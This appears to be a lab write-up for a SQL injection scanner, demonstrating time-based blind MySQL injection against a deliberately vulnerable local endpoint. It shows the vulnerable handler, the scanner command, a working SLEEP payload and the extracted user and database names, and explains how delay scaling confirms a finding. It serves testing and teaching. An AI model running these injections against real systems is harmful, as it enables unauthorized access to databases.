# LAB-03 — MySQL time-based blind

**Target** `http://127.0.0.1:8000/mysql/time?id=1`
**Transcript** [`../transcripts/LAB-03-mysql-time-based.txt`](../transcripts/LAB-03-mysql-time-based.txt)

## The sink

The handler runs the injected query, discards the result, ignores errors, and
always returns the same page:

```python
try:
    my_all(q)
except Exception:
    pass
return Response(PAGE.format(body="<p>Request processed.</p>"), mimetype="text/html")
```

Every response is byte-identical. There is no boolean oracle and no error text —
only how long the server takes to answer.

## The run

```sh
sqlex -u "http://127.0.0.1:8000/mysql/time?id=1" -t T -b --flush-session \
      --threads 4 --time-sec 2 --current-db --current-user
```

## Result

```
  Technique: time-based blind
  Payload  : (SELECT(0)FROM(SELECT(SLEEP(2)))a)
  Evidence : baseline mean=0.01s stddev=0.00s max=0.01s threshold=1.51s;
             sleep(0) avg 0.01s, sleep(2) avg 2.01s, sleep(4) 4.02s
             — delay scales with the injected value

[INFO] current user: 'root@%'
[INFO] current database: 'shop'
```

## Why the evidence line matters

Time-based detection is where scanners invent findings: a slow response is not a
proof. What is recorded here is a model, not a threshold guess.

1. The endpoint's own latency is sampled first (`--time-samples`, default 3) to
   get mean and standard deviation.
2. The decision threshold is derived from that distribution (`1.51s` here for a
   requested 2s sleep), not from a fixed constant.
3. Confirmation requires the delay to **scale**: `sleep(0)` must stay fast,
   `sleep(2)` must take ~2s, `sleep(4)` ~4s. A congested server or a slow
   backend query cannot produce that relationship; only injected control flow can.

The cost is time. 107 requests took 69.4s — roughly 2s of deliberate sleep per
extracted bit. This is the technique of last resort, and the transcript shows why
you reach for `-t E` or `-t B` first.

## Ground truth

`current_user` is `root@%` and the database is `shop`, matching the container
configuration in `labs/docker-compose.yml`.
